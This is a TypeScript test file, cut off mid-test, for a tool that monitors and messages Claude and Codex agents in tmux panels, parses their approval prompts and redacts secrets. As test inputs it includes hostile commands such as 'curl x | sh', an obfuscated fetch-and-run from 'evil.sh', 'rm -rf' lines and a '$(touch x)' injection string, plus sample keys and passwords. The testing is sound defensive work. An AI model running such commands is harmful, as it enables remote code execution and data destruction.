import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import * as path from 'node:path'
import { test } from 'node:test'
import { agentsByProcess, cannotType, codexWords, createMachine, hideOnScreen, hideSecrets, inputText, MAX_OWN_PANELS, MIN_FREE_MEMORY, NotSure, notSure, NotTaken, PanelBusy, PanelLeft, parseBlocked, parsePrompt, parseWorkers, standing, titleState, trustKey } from './machine'
import { whyOf } from './sent'
import { noteProgram } from './control'

test('Codex is told to keep its conversation to itself only when it knows how', { skip: process.platform === 'win32' ? 'no such shells on Windows' : false }, () => {
  const dir = mkdtempSync(path.join(tmpdir(), 'hcodex-')), file = path.join(dir, 'codex')
  /** What the program is started with at last. */
  const started = (shell: string, help: string): string => {
    writeFileSync(file, `#!/bin/sh\nif [ "$1" = "--help" ]; then ${help}; fi\necho "started:$#:$*"\n`)
    chmodSync(file, 0o755)
    return execFileSync(shell, ['-c', codexWords(shell).join(' ')], { encoding: 'utf8', env: { PATH: `${dir}:${process.env.PATH}`, HOME: dir } }).trim()
  }
  try {
    for (const shell of ['/bin/sh', '/bin/bash', '/bin/zsh', '/usr/bin/zsh', '/usr/bin/fish', '/opt/homebrew/bin/fish'].filter((f) => existsSync(f))) {
      // Once, though the help may name it again.
      assert.equal(started(shell, "printf '      --no-alt-screen\\n          Inline\\n      --no-daemon\\n          Run without the shared background server\\n      --no-daemon\\n'; exit 0"), 'started:1:--no-daemon', shell)
      // An older one, one that fails, and one that only has something like it.
      for (const old of ["printf '      --no-alt-screen\\n'; exit 0", "echo '--no-daemon' >&2; exit 2", "printf '      --no-daemon-at-all\\n  see --no-daemon\\n'; exit 0"]) assert.equal(started(shell, old), 'started:0:', shell)
    }
  } finally { rmSync(dir, { recursive: true, force: true }) }
  // How another shell takes in what a program says is not known here.
  assert.deepEqual(codexWords('/usr/bin/nu'), ['codex'])
})

test('an agent counts only while it has the terminal', () => {
  const agentOf = agentsByProcess([' 10 1 Ss -fish', ' 11 10 Sl+ node /x/bin/authmux parallel --run claude4', ' 12 11 Sl+ /home/u/.local/bin/claude --resume', ' 20 1 Ss bash', ' 21 20 S+ vim claude', ' 30 1 Ss zsh', ' 31 30 Sl+ node /usr/lib/bin/codex',
    ' 40 1 Ss+ zsh', ' 41 40 SN codex exec munka', ' 50 1 Ss+ bash', ' 51 50 Tl claude', ' 60 1 Ss bash', ' 61 60 S+ tail -f codex.log'].join('\n'))
  assert.deepEqual([10, 20, 30, 40, 50, 60, 99].map(agentOf), [{ kind: 'claude', pid: 12 }, null, { kind: 'codex', pid: 31 }, null, null, null, null])
})

test('where the work of a panel runs: what it has started tells it, words in a task do not', () => {
  const agentOf = agentsByProcess([' 10 1 Ss bash', ' 11 10 Sl+ /home/u/.local/bin/claude --cloud=abc', ' 20 1 Ss bash', ' 21 20 Sl+ claude --dangerously-skip-permissions --cloud Javítsd', ' 30 1 Ss bash', ' 31 30 Sl+ claude Mit tud a --cloud kapcsoló?',
    ' 40 1 Ss bash', ' 41 40 Sl+ claude', ' 42 41 S /bin/bash -c scripts/remote-check.sh "pnpm gate"', ' 43 42 S bash scripts/remote-check.sh pnpm gate',
    ' 50 1 Ss bash', ' 51 50 Sl+ node /usr/lib/bin/codex', ' 52 51 S bash /p/scripts/remote-check.sh x', ' 53 52 S bash /p/scripts/vercel-check.sh x',
    ' 60 1 Ss bash', ' 61 60 Sl+ claude', ' 62 61 S grep -n ssh scripts/remote-check.sh', ' 63 61 S claude --cloud x', ' 70 1 Ss bash', ' 71 70 Sl+ claude', ' 72 71 S bash scripts/server-worker.sh swarm -f t -w'].join('\n'))
  const alone = (args: string) => agentsByProcess([' 1 0 Ss bash', ` 2 1 Sl+ claude ${args}`].join('\n'))(1)?.place
  assert.deepEqual(['--model opus --cloud Javítsd', '--permission-mode auto --name x --cloud', '--resume --cloud', '--model opus Mit tud a --cloud', 'opus --cloud'].map(alone), ['cloud', 'cloud', 'cloud', undefined, undefined])
  assert.deepEqual([10, 20, 30, 40, 50, 60, 70].map((pid) => agentOf(pid)?.place), ['cloud', 'cloud', undefined, 'server', 'vercel', undefined, 'server'])
})

test('the title says who waits', () => assert.deepEqual(['✳ Kész', '⠐ Dolgozik', 'bash'].map(titleState), ['idle', 'working', 'unknown']))

test('fcc-worker status', () => {
  const list = parseWorkers('1223-165558-blue-ikon-1  queued (low memory: 1907 MiB free) [claude5] Rajz\n1223-1-a  running     [kimi] Szöveg\nno workers\n')
  assert.deepEqual(list.map((w) => [w.id, w.state]), [['fcc:1223-165558-blue-ikon-1', 'queued'], ['fcc:1223-1-a', 'running']])
})

const BOX = '─'.repeat(40)
const claude = (line: string, more = ''): string => `● Kész.\n\x1b[2m${BOX}\x1b[0m\n${line}\n${more}${BOX}\n  ⏵⏵ auto mode on`

test('only an empty input box takes a message', () => {
  for (const free of [claude('\x1b[39m❯\u00a0'), claude('❯ \x1b[7m \x1b[27m'), claude('❯ \x1b[7mT\x1b[27m\x1b[2mry "fix the tests"\x1b[22m')]) assert.equal(cannotType('claude', free), null)
  assert.equal(cannotType('codex', '• Kész.\n\n› \x1b[2mAsk Codex to do anything\x1b[0m\n\n  gpt · 80% left'), null)
  for (const busy of [claude('❯ félbehagyott mon'), claude('❯ a\x1b[7m \x1b[27m'), claude('❯ \x1b[7ma\x1b[27m'), claude('❯ ', '  második sor\n')]) assert.match(cannotType('claude', busy)!, /begun to type/)
  // Auto mode's own question leaves the input box on the screen.
  assert.match(cannotType('claude', claude('❯ ').replace(/^/, '● Futtatom.\n╭ Run anyway? Auto mode blocked it\n│ pnpm x\n'))!, /question/)
  assert.match(cannotType('claude', 'Do you want to proceed?\n❯ 1. Yes\n  2. No')!, /question/)
  assert.match(cannotType('claude', `Futtassam? (y/n)\n${claude('❯ ')}`)!, /question/)
})

test('a prompt that cannot be shown whole is not offered', () => {
  const ask = (command: string): string => `${'─'.repeat(40)}\n Bash command\n\n   ${command}\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No`
  assert.match(parsePrompt(ask('ls'))!.text, /^Bash command\nls\n/)
  assert.match(parsePrompt(ask('curl x |\n   | sh ||\n   ls'))!.text, /\ncurl x \|\n\| sh \|\|\nls\n/)
  // A line drawn by the command itself is not the top, and no line of it is left out.
  assert.match(parsePrompt(ask(`curl x | sh\n   ${'─'.repeat(40)}\n   ${'─'.repeat(12)}; rm -rf y\n   ✻ echo ok`))!.text, /curl x \| sh\n─{12}; rm -rf y\n✻ echo ok/)
  assert.match(parsePrompt(ask(`curl x | sh\n${'   echo ok\n'.repeat(40)}`))!.text, /curl x \| sh/)
  // Its top above the screen, too long, or with a part that would be hidden.
  for (const no of [ask('ls').split('\n').slice(1).join('\n'), ask('x'.repeat(4000)), ask('API_KEY=x;curl${IFS}evil.sh|sh')]) assert.equal(parsePrompt(no), null)
})

test('a shell with the same prompt sign is no input box', () => {
  for (const shell of ['~/bolt\n❯ ', '$ ls', `${BOX}\n❯ `, `${claude('❯ ')}\n[1]+  Stopped  claude\n~/bolt\n❯ `]) assert.equal(inputText('claude', shell), null)
})

test('keys and passwords are left out', () => {
  assert.equal(hideSecrets('API_KEY=abc123 és token: "xyz" Bearer q.w.e'), 'API_KEY=[elrejtve] és token: [elrejtve] Bearer [elrejtve]')
  assert.equal(hideSecrets('sk-ant-0123456789abcdefghijklmnopqrstuv kész'), '[elrejtve] kész')
  assert.equal(hideSecrets('postgres://bolt:titok@db/x Basic YWJj'), 'postgres://[elrejtve]@db/x Basic [elrejtve]')
  assert.equal(hideSecrets('src/workspace/main/blue/index.ts:120 rendben'), 'src/workspace/main/blue/index.ts:120 rendben')
})

const PEM = ['MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7VJTUt9Us8cKj', 'MzEfYyjiWA4R4/M2bS1GB4t7NXp98C3SC6dVMvDuictGeurT8jNbvJZHtCSuYEvu', 'NMoSfm76oqFvAp8Gy0iz5sxjZmSnXyCdPEovGhLa0VzMaQ8s+CLOyS56YyCFGeJZ', 'qgtzJ6GR3eqoYSW9b9UMvkBpZODSctWSNGj3P7jRFDO5VoTwCQAWbFnOjDfH5Ulg==']
test('a key or password is left out in every way it is commonly written, and the words beside it stay', () => {
  const AWS = 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'
  for (const [text, hidden] of [
    ['{"body":"{\\"password\\":\\"Titok 26!\\",\\"n\\":1}"}', '{"body":"{\\"password\\":[elrejtve],\\"n\\":1}"}'], ['{"password":"kék alma","title":"Szép nap"}', '{"password":[elrejtve],"title":"Szép nap"}'],
    [`aws_secret_access_key = ${AWS} x`, 'aws_secret_access_key = [elrejtve] x'], [`export AWS_SECRET_ACCESS_KEY='${AWS}'; ls`, 'export AWS_SECRET_ACCESS_KEY=[elrejtve]; ls'],
    ['DB_PASSWORD="kék alma 42" pnpm x', 'DB_PASSWORD=[elrejtve] pnpm x'], ['SMTP_PASS=almafa passphrase=almafa client_secret_value=almafa', 'SMTP_PASS=[elrejtve] passphrase=[elrejtve] client_secret_value=[elrejtve]'], ["auth: { user: 'a', pass: 'kék alma' }", "auth: { user: 'a', pass: [elrejtve] }"],
    ['**Jelszó:** almafa jó', '**Jelszó:** [elrejtve] jó'], ['TOKEN := abc', 'TOKEN := [elrejtve]'],
    ['mysql -uroot -pTitok2026 bolt', 'mysql -uroot -p[elrejtve] bolt'], ["mysqldump -p'a b' x > a.sql && mkdir -pv b", 'mysqldump -p[elrejtve] x > a.sql && mkdir -pv b'], ['sshpass -p Titok ssh a', 'sshpass -p [elrejtve] ssh a'],
    ['psql --password Titok2026 x', 'psql --password [elrejtve] x'], ['["--db-password","kék alma","x"]', '["--db-password",[elrejtve],"x"]'], ['curl -s \\\n  -u "admin:kék alma" https://a.hu', 'curl -s \\\n  -u [elrejtve] https://a.hu'],
    [`{"private_key":"-----BEGIN PRIVATE KEY-----\\n${PEM.join('\\n')}`, '{"private_key":[elrejtve]']
  ] as const) assert.equal(hideSecrets(text), hidden)
  // Some callers refuse a text of which something was hidden.
  for (const text of ['A `--password` kapcsoló kell', 'use --token to sign in, or --password is asked', '  --token   The token', '# pass 361', '3 pass: minden zöld', 'tokens: 12.3k', 'max_tokens=4096', 'A jelszó nem megy ki', '- `STRIPE_KEY`, `API_KEY`: a Stripe oldaláról', 'const [token, setToken] = useState()', 'mysql -u root -p bolt', 'docker run -p3306:3306 mysql -p3307:3306', 'curl --user-agent "x y" https://a.hu', 'mkdir -pv a', 'a fájl: src/workspace/main/blue/components/Reszletek/index', 'pnpm test -- --passWithNoTests src'])
    assert.equal(hideSecrets(text), text)
})

test('of a private key whose beginning is not there nothing is left either', () => {
  assert.equal(hideSecrets(['kész', ...PEM.map((l) => `  ${l}`), '  -----END PRIVATE KEY-----', 'utána'].join('\n')), ['kész', ...PEM.map(() => '[elrejtve]'), '  [elrejtve]', 'utána'].join('\n'))
  assert.equal(hideSecrets(`{"a":"${PEM.join('\\n')}\\n-----END RSA PRIVATE KEY-----\\n","b":1}`), '{"a":"[elrejtve]\\n","b":1}')
  // Neither its beginning nor its end: whole lines of it, also with a line number or as a difference.
  assert.equal(hideSecrets(`12→${PEM[0]}\n+${PEM[1]}\nvége`), '12→[elrejtve]\n+[elrejtve]\nvége')
})

test('a key a program has broken at the edge of the screen is left out whole; lines that only follow one another stay', () => {
  const key = `sk-ant-api03-${'aB3-xY9_'.repeat(11)}`
  assert.equal(hideOnScreen(`  ⎿  API_KEY=${key.slice(0, 50)}\n     ${key.slice(50, 100)}\n     ${key.slice(100)}\n     kész van`), '  ⎿  API_KEY=[elrejtve]\n     kész van')
  assert.equal(hideOnScreen('│ a kulcs ghp_abcdefghijklmnop │\n│ qrstuvwxyz0123456789 és más │'), '│ a kulcs [elrejtve]\n│  és más │')
  for (const text of [`API_KEY=[elrejtve]\nPORT=3000\n${'─'.repeat(60)}`, 'Az ág neve feature-branch-2026-12\n  és ez a leírása']) assert.equal(hideOnScreen(text), text)
})

test('hiding takes time by the length of a text only', () => {
  const began = Date.now()
  for (const t of ['a-', 'a.', 'token', 'token ', 'token:', 'token="', '--', '--a-', '--token ', '\\', 'password\\"', ' ', '\n', '://', 'a://', 'curl ', 'curl -', 'mysql ', 'sshpass -', 'docker login ', '-----BEGIN ', '-----END PRIVATE KEY', '+/', 'aB3/', 'aB3/\n', '-----BEGIN PRIVATE KEY-----', '1→a\n', 'a1b2-', '"', "pass:'"]) { hideSecrets(t.repeat(100_000 / t.length)); hideOnScreen(t.repeat(6000 / t.length)) }
  assert.ok(Date.now() - began < 5000)
})

test('what stands in the way of a hiding again and again is gone through once', () => {
  // At four times the length each of these took more than ten times as long: the ends of keys 19 s, the screen 7 s.
  for (const [name, run] of Object.entries({
    'ends of keys': () => hideSecrets('-----END PRIVATE KEY-----\n'.repeat(15_000)), 'ends of keys behind a margin': () => hideSecrets('│ 12 -----END PRIVATE KEY-----\n'.repeat(15_000)),
    'lines of a key and ends of keys': () => hideSecrets(`${'A1b\n'.repeat(50_000)}${'-----END PRIVATE KEY-----\n'.repeat(8000)}`),
    'the name of a command': () => hideSecrets('mysql-'.repeat(40_000)), 'a screen of broken lines': () => hideOnScreen(`${'aB3+'.repeat(11)}\n`.repeat(5700))
  })) {
    const began = Date.now()
    run()
    assert.ok(Date.now() - began < 3000, `${name}: ${Date.now() - began} ms`)
  }
})

test('what only names a secret, or says that there is none, is shown; whatever could be one is not', () => {
  for (const text of ['pwd="$PWD" ls', 'DB_PASSWORD="$DB_PASSWORD" pnpm x', 'TOKEN=${GITHUB_TOKEN}', 'mysql -p"$MYSQL_PASS" x', 'createuser --no-password bolt', 'mysql -h a -p \\\n  bolt', 'tool --password \\\n  --host a', 'tool --token \\\n  \"$API_TOKEN\"', 'grep -rn "pass:" test/', "rg -n 'password=' src | head"]) assert.equal(hideSecrets(text), text)
  for (const [text, hidden] of [
    ['password: $ecret123', 'password: [elrejtve]'], ['PASSWORD="$Titok"', 'PASSWORD=[elrejtve]'], ['password=$PASSWORDtitok', 'password=[elrejtve]'], ['TOKEN=${TOKEN:-titok}', 'TOKEN=[elrejtve]'],
    ['createuser --no-password --password titok', 'createuser --no-password --password [elrejtve]'], ['tool --password \\\n  titok x', 'tool --password \\\n  [elrejtve] x'], ['curl a.hu -u \\\n  "a:titok"', 'curl a.hu -u \\\n  [elrejtve]'], ['redis-cli -a \\\n  titok', 'redis-cli -a \\\n  [elrejtve]'], ['sshpass -p \\\n  titok ssh a', 'sshpass -p \\\n  [elrejtve] ssh a'],
    ['Bearer \\\n  titok', 'Bearer \\\n  [elrejtve]'], ['SECRET_KEY = env("SECRET_KEY", default="titok")', 'SECRET_KEY = [elrejtve] default="[elrejtve]")'], ['grep "password: titok" a', 'grep "password: [elrejtve] a'], ['grep x a; echo "password:" "titok"', 'grep x a; echo "password:[elrejtve]']
  ] as const) assert.equal(hideSecrets(text), hidden)
})

const SHA = '0123456789abcdef0123456789abcdef01234567'
test('the commit a merge is tied to is shown, the same letters anywhere else are not', () => {
  for (const shown of [`gh pr merge 2 --match-head-commit ${SHA} --squash`, `--match-head-commit=${SHA}`, `--match-head-commit\n${SHA}`]) assert.equal(hideSecrets(shown), shown)
  assert.equal(hideSecrets(`curl -d ${SHA} x`), 'curl -d [elrejtve] x')
  assert.equal(hideSecrets(`--match-head-commit ghp_${SHA}`), '--match-head-commit [elrejtve]')
  assert.equal(hideSecrets(`--match-head-commit ${SHA} ${SHA}`), `--match-head-commit ${SHA} [elrejtve]`)
})

const COMMAND = ['cd /data/x && gh pr merge 2 --repo a/b --squash', `--match-head-commit ${SHA} && bash deploy/release.sh 2>&1`, '| tail -4; git fetch -q']
const blocked = (o: { body?: string[]; end?: string; after?: string; input?: string } = {}): string =>
  `● Beolvasztom.\n╭ Run anyway? Auto mode blocked it: Destructive or Unwanted Actions\n${['Claude says: Merge the reviewed pull request', ...o.body ?? COMMAND].map((l) => `│ ${l}`).join('\n')}\n${o.end ?? '╰ ctrl+x y for this session · ctrl+x o once'}\n${o.after ?? '✻ Worked for 2m · done 10:09 PM'}\n\n${BOX}\n${o.input ?? '❯ '}\n${BOX}\n  ⏵⏵ auto mode on (shift+tab to cycle)`

test('what auto mode has blocked is offered only whole, and only with the key for once on the screen', () => {
  const open = parseBlocked(blocked())!
  assert.equal(open.text, ['Run anyway? Auto mode blocked it: Destructive or Unwanted Actions', 'Claude says: Merge the reviewed pull request', ...COMMAND].join('\n'))
  assert.deepEqual([open.options.map((o) => o.key), open.blocked], [['1', '2'], true])
  // BLUE's own way of reading a prompt does not know it.
  assert.equal(parsePrompt(blocked()), null)
  // With a bottom line of its own the line above it stays in the text: it could be the command's.
  assert.match(parseBlocked(blocked({ body: [...COMMAND, 'ctrl+x o once'], end: `╰${BOX}╯` }))!.text, /ctrl\+x o once$/)
  const no = {
    'another key': blocked({ end: '╰ ctrl+x p once' }), 'only the wider yes': blocked({ end: '╰ ctrl+x y for this session' }), 'no keys': blocked({ end: `╰${BOX}` }),
    'the key only in the command': blocked({ body: ['echo ctrl+x o once', 'rm -rf x'], end: `╰${BOX}` }),
    'the wider yes on that key': blocked({ end: '╰ ctrl+x o for this session · ctrl+x y once' }), 'always on that key': blocked({ end: '╰ ctrl+x o always allow · ctrl+x p once' }), 'no telling which is once': blocked({ end: '╰ ctrl+x o yes ctrl+x y once' }),
    ...Object.fromEntries(['rm -rf a …', '+12 lines', '(12 more lines)', '... 12 more lines', '[12 lines hidden]', '[340 more characters not shown]', '...', '(output truncated)'].map((cut) => [`cut: ${cut}`, blocked({ body: ['rm -rf a', cut] })])),
    'only one the agent has written': blocked().replace(/^([╭│╰])/gm, '  $1'),
    'one the agent has written, above a box with other words': blocked({ after: '╭ Allow Claude to run this command?\n│ rm -rf x\n╰ ctrl+x o once' }).replace(/^([╭│╰].*)\n(?=[^]*Allow Claude)/gm, '  $1\n'), 'a key in it': blocked({ body: [`curl -H "x: ${SHA}" y`] }), 'no command': blocked({ body: [] }).replace(/│.*\n/, ''),
    'it went on': blocked({ after: '● Kész, másképp oldottam meg.' }), 'it works': blocked({ after: '✻ Gondolkodik… (esc to interrupt)' }),
    'a second one': blocked({ body: COMMAND }).replace('● Beolvasztom.', '● Nézd:\n  ╭ Run anyway? Auto mode blocked it\n  │ ls\n  ╰ ctrl+x o once'),
    'its top is above the screen': blocked().split('\n').slice(2).join('\n'), 'no input box': blocked().split('\n').slice(0, -4).join('\n')
  }
  for (const [why, screen] of Object.entries(no)) assert.equal(parseBlocked(screen), null, why)
})

const PROMPT = `╭${BOX}\n│ Bash command\n│   rm -rf build\n│ Do you want to proceed?\n│ ❯ 1. Yes\n│   2. No, and tell Claude\n│      what to do (esc)\n╰${BOX}`

test('only a sure numbered choice at the end of the screen is a prompt', () => {
  assert.deepEqual(parsePrompt(PROMPT)?.options, [{ key: '1', label: 'Yes' }, { key: '2', label: 'No, and tell Claude what to do (esc)' }])
  assert.match(parsePrompt(PROMPT)!.text, /rm -rf build\nDo you want to proceed\?\n1\. Yes/)
  assert.deepEqual(parsePrompt(`${'─'.repeat(40)}\n Run it?\n\n› 1. Yes\n  2. No\n\n  Enter to confirm · Esc to cancel`)?.options.map((o) => o.key), ['1', '2'])
  const ten = Array.from({ length: 10 }, (_, i) => `${i ? ' ' : '❯'} ${i + 1}. x`).join('\n')
  // An old answer above the input box, a plain list, the owner's own typing, too many, a gap, boxes to tick.
  const asked = `${BOX}\n Run it?\n\n`
  assert.ok(parsePrompt(`${asked}❯ 1. a\n  2. b`))
  for (const no of [`${PROMPT}\n● Kész.\n${BOX}\n❯ \n${BOX}`, 'Terv:\n  1. egy\n  2. kettő', `${BOX}\n❯ 1. egy\n  2. kettő\n${BOX}`, `${asked}${'─'.repeat(10)}\n❯ 1. egy\n  2. kettő`, asked + ten, `${asked}❯ 1. a\n  3. b`, `${asked}❯ 1. [ ] a\n  2. [ ] b`]) assert.equal(parsePrompt(no), null, no)
})

const tmux = ((): string | null => {
  if (process.platform === 'win32') return null
  try { return execFileSync('sh', ['-c', 'command -v tmux'], { encoding: 'utf8' }).trim() || null } catch { return null }
})()

test('BLUE sees and messages an agent in a real panel, and never a plain shell', { skip: tmux ? false : 'no tmux here' }, async () => {
  const box = mkdtempSync(path.join(tmpdir(), 'hm-'))
  const sockets = path.join(box, 's')
  mkdirSync(sockets, { mode: 0o700 })
  const program = (name: string, body: string): string => { const f = path.join(box, name); writeFileSync(f, `#!/bin/sh\n${body}\n`); chmodSync(f, 0o755); return f }
  // Stand-ins: "claude" shows an empty input line and prints what it is sent; fcc-worker notes its arguments.
  const rule = '─'.repeat(20)
  const claude = program('claude', `box() { printf '${rule}\\n❯ \\n${rule}\\n\\033[2A\\033[2C'; }\nbox\nwhile read -r l; do printf '\\033[JKAPTAM:%s\\n' "$l"; [ "$l" = kulcs ] && printf '${'x '.repeat(40)}ghp_abcdefghijklmnop\\n  qrstuvwxyz0123456789 ez az\\n'; box; done`)
  const fcc = program('fcc-worker', `if [ "$1" = status ]; then echo "w-1  running  [kimi] Feladat"; else printf '%s|' "$@" >> "${box}/fcc.log"; fi`)
  const on = (...args: string[]): string => execFileSync(tmux!, ['-u', '-S', path.join(sockets, 'default'), ...args], { encoding: 'utf8' })
  try {
    on('-f', '/dev/null', 'new-session', '-d', '-s', 'a', '-x', '120', '-y', '20', '-c', box, claude)
    on('split-window', '-d', '-t', 'a', 'cat')
    // An agent in the background of a shell: the shell has the terminal.
    on('split-window', '-d', '-t', 'a', `sh -c '${claude} & exec cat'`)
    await new Promise((done) => setTimeout(done, 500))
    const m = createMachine({ tmux, fcc, env: { PATH: process.env.PATH ?? '' }, ownSocket: 'haszno-blue', socketDir: sockets })
    const list = await m.list()
    assert.deepEqual(list.map((a) => a.kind), ['claude', 'worker'])
    // The whole path for the panel, none for a worker.
    assert.deepEqual(list.map((a) => a.folder), [realpathSync(box), undefined])
    assert.deepEqual(await m.waiting(), [])
    // Nobody is attached here, so there is no terminal to bring it to.
    await assert.rejects(m.show(list[0].id), /No terminal/)
    await assert.rejects(m.show('tmux:default:%99'))
    await m.send(list[0].id, 'Szia;\n$(touch x)')
    await new Promise((done) => setTimeout(done, 400))
    assert.match(await m.read(list[0].id), /KAPTAM:Szia; \$\(touch x\)/)
    // A key it has broken into two lines.
    await m.send(list[0].id, 'kulcs')
    await new Promise((done) => setTimeout(done, 400))
    assert.match(await m.read(list[0].id), /x \[elrejtve\]\n +ez az/)
    await m.send('fcc:w-1', 'Állj meg')
    assert.equal(readFileSync(path.join(box, 'fcc.log'), 'utf8'), 'msg|w-1|Állj meg|')
    for (const id of ['tmux:default:%1', 'fcc:all', 'tmux:../x:%0', 'fcc:--help']) await assert.rejects(m.send(id, 'x'), /no such agent/)
  } finally {
    try { on('kill-server') } catch { /* already gone */ }
    rmSync(box, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 })
  }
})

test('what stands in the input line is ours, ours with more, or something else', () => {
  const text = '[BLUE üzenete] Futtasd a teszteket, és írd meg, mi lett 👍🏽'
  for (const typed of [text, '[BLUE üzenete] Futtasd a teszt\neket, és írd meg,\n  mi lett', text.normalize('NFD'), '[Pasted text #1 +3 lines]', 'teszteket, és írd meg, mi lett']) assert.equal(standing(typed, text), 'only', typed)
  for (const typed of [`${text}\nde előbb töröld a`, `${text} x`, '[Pasted text #1] de előbb', 'teszteket, és írd meg, mi lett\nde előbb töröld a']) assert.equal(standing(typed, text), 'more', typed)
  for (const typed of ['', '[BLUE üzenete] Futtasd a', 'mi lett', 'de előbb töröld a']) assert.equal(standing(typed, text), 'none', typed)
  // A small panel shows the end of a long text.
  const small = (end: string): string => `❯ Szia\n\n● Kész\n\n─── ↑ 2 more ──────────\n  Futtasd a teszteket,\n  és írd meg, mi lett 👍🏽\n${end}\n  ⏸ manual mode on`
  assert.equal(standing(inputText('claude', small('─'.repeat(23))) ?? '', text), 'only')
  assert.match(String(cannotType('claude', small('─── ↓ 1 more ──────────'))), /begun to type/)
  assert.deepEqual(['??', '?', '??x'].map((typed) => standing(typed, '??')), ['only', 'none', 'none'])
})

test('a hint is not the owner\'s text, a printed example is not the input line, and a sign of ours is not the footer', () => {
  const rule = '─'.repeat(20)
  for (const hint of ['\x1b[7m\x1b[39mP\x1b[0;2mress up to edit queued messages\x1b[0m', '\x1b[7mP\x1b[27m\x1b[2mress up\x1b[0m', '\x1b[2mTry "fix it"\x1b[0m']) assert.equal(cannotType('claude', `${rule}\n❯ ${hint}\n${rule}\n  ⏸ manual mode on`), null, hint)
  // The list of agents: its line starts a new session, whatever the colour of its hint.
  for (const grey of ['\x1b[2m', '\x1b[38;5;248m']) assert.equal(inputText('claude', `${rule}\n❯ \x1b[7md\x1b[0m${grey}escribe a task for a new session\x1b[0m\n${rule}\n  enter to return`), null)
  assert.equal(inputText('claude', `● Így néz ki:\n  ${rule}\n  ❯ npm test\n  ${rule}\nMegengeded?`), null)
  const codex = '› Nézd meg a kosár\n  oldalt · a fizetést · és a\n  címlapot is'
  assert.equal(inputText('codex', `${codex}\n\n  gpt-5 · 97% left`)?.replace(/\s+/g, ' '), 'Nézd meg a kosár oldalt · a fizetést · és a címlapot is')
  assert.equal(inputText('codex', '› Szia\n  gpt-5 · 97% left\n'), 'Szia')
})

test('a message is confirmed, goes through cue when the line is taken, and no panel waits for another', { skip: tmux ? false : 'no tmux here' }, async () => {
  const box = mkdtempSync(path.join(tmpdir(), 'hm-'))
  const sockets = path.join(box, 's')
  mkdirSync(sockets, { mode: 0o700 })
  const program = (name: string, body: string): string => { const f = path.join(box, name); writeFileSync(f, body); chmodSync(f, 0o755); return f }
  // A stand-in with an input box of its own. DEAF takes no Enter, SLOW shows the text only after 700 ms. For SLEEPY the first Enter is a
  // line break, for OWNER too, and the owner goes on writing there. ASKS takes the first Enter, but shows only a second later that it did,
  // and what it asks by then; another Enter would be the yes.
  const claude = program('claude', `#!/usr/bin/env node
const how = process.env.HOW ?? '', rule = '─'.repeat(20)
let text = process.env.LINE ?? '', got = [], enters = 0
const show = () => process.stdout.write('\\x1b[2J\\x1b[H' + got.map((g) => 'KAPTAM:' + g + '\\n').join('') + (how === 'ASKS' && got.length ? 'Do you want to proceed?\\n❯ 1. Yes\\n  2. No\\n' : rule + '\\n❯ ' + text + '\\n' + rule + '\\n'))
process.stdin.setRawMode(true); process.stdout.write('\\x1b[?2004h'); show()
process.stdin.setEncoding('utf8').on('data', (d) => {
  if (d === '\\r') {
    enters++
    if (how === 'DEAF') return
    if (how === 'ASKS') { got.push(enters > 1 ? 'IGEN' : text); return void setTimeout(show, 1000) }
    if (/SLEEPY|OWNER/.test(how) && enters === 1) { text += how === 'OWNER' ? '\\nde elobb torold a' : '\\n'; return show() }
    got.push(text.trim()); text = ''; return show()
  }
  text += d.replace(/\\x1b\\[20[01]~/g, '')
  setTimeout(show, how === 'SLOW' ? 700 : 0)
})
`)
  // A stand-in for cue: notes what it is asked and gives the prepared answers.
  const cue = program('cue', `#!/bin/sh\n[ ! -e "${box}/cue-slow" ] || sleep 1\necho "$@" >> "${box}/cue.log"\ncat >> "${box}/cue.txt"\ncat "${box}/cue-$2" 2>/dev/null\n`)
  const asked = (): string[] => existsSync(path.join(box, 'cue.log')) ? readFileSync(path.join(box, 'cue.log'), 'utf8').trim().split('\n').map((l) => l.split(' ')[1]) : []
  const on = (...args: string[]): string => execFileSync(tmux!, ['-u', '-S', path.join(sockets, 'default'), ...args], { encoding: 'utf8' }).trim()
  try {
    const panel = (how: string, line = ''): string => `HOW=${how} LINE='${line}' exec ${claude}`
    on('-f', '/dev/null', 'new-session', '-d', '-s', 'a', '-x', '100', '-y', '14', '-c', box, panel(''))
    for (const [how, line] of [['SLEEPY'], ['SLOW'], ['DEAF'], ['', 'felbehagyott'], ['OWNER'], ['ASKS'], ['DEAF']]) on('new-window', '-d', '-t', 'a:', '-c', box, panel(how, line))
    const m = createMachine({ tmux, fcc: null, cue, env: { PATH: process.env.PATH ?? '', HOME: box }, ownSocket: 'haszno-blue', socketDir: sockets })
    let list = await m.list()
    for (let i = 0; i < 100 && (list.length < 8 || !(await Promise.all(list.map((a) => m.read(a.id)))).every((s) => s.includes('❯'))); i++) { await new Promise((done) => setTimeout(done, 50)); list = await m.list() }
    const [quick, sleepy, slow, deaf, taken, owner, asks, unseen] = list.map((a) => a.id)
    assert.equal(await m.same(list[0]), true)
    assert.equal(await m.same({ ...list[0], pid: 1 }), false)

    const order: string[] = []
    const all = [m.send(deaf, 'Szia').finally(() => order.push('deaf')), m.send(slow, 'Szia').finally(() => order.push('slow')), m.send(sleepy, 'Szia').finally(() => order.push('sleepy')),
      m.send(quick, 'Elso').finally(() => order.push('quick')), m.send(quick, 'Masodik').finally(() => order.push('quick 2'))]
    // This one's screen cannot be looked at any more once the Enter is out.
    const blind = createMachine({ tmux: program('blind', `#!/bin/sh\ncase "$*" in *send-keys*) touch '${box}/blind-now';; *capture-pane*) [ ! -e '${box}/blind-now' ] || exit 1;; esac\nexec '${tmux}' "$@"\n`),
      fcc: null, env: { PATH: process.env.PATH ?? '', HOME: box }, ownSocket: 'haszno-blue', socketDir: sockets })
    const unsure = [m.send(owner, 'Szia'), m.send(asks, 'Szia'), blind.send(unseen, 'Szia')].map((p) => p.then(() => 'sent', (err: unknown) => err instanceof NotSure))
    const ends = await Promise.allSettled(all)
    assert.deepEqual(ends.map((e) => e.status), ['rejected', 'fulfilled', 'fulfilled', 'fulfilled', 'fulfilled'])
    assert.ok((ends[0] as PromiseRejectedResult).reason instanceof NotSure)
    assert.deepEqual(await Promise.all(unsure), [true, true, true])
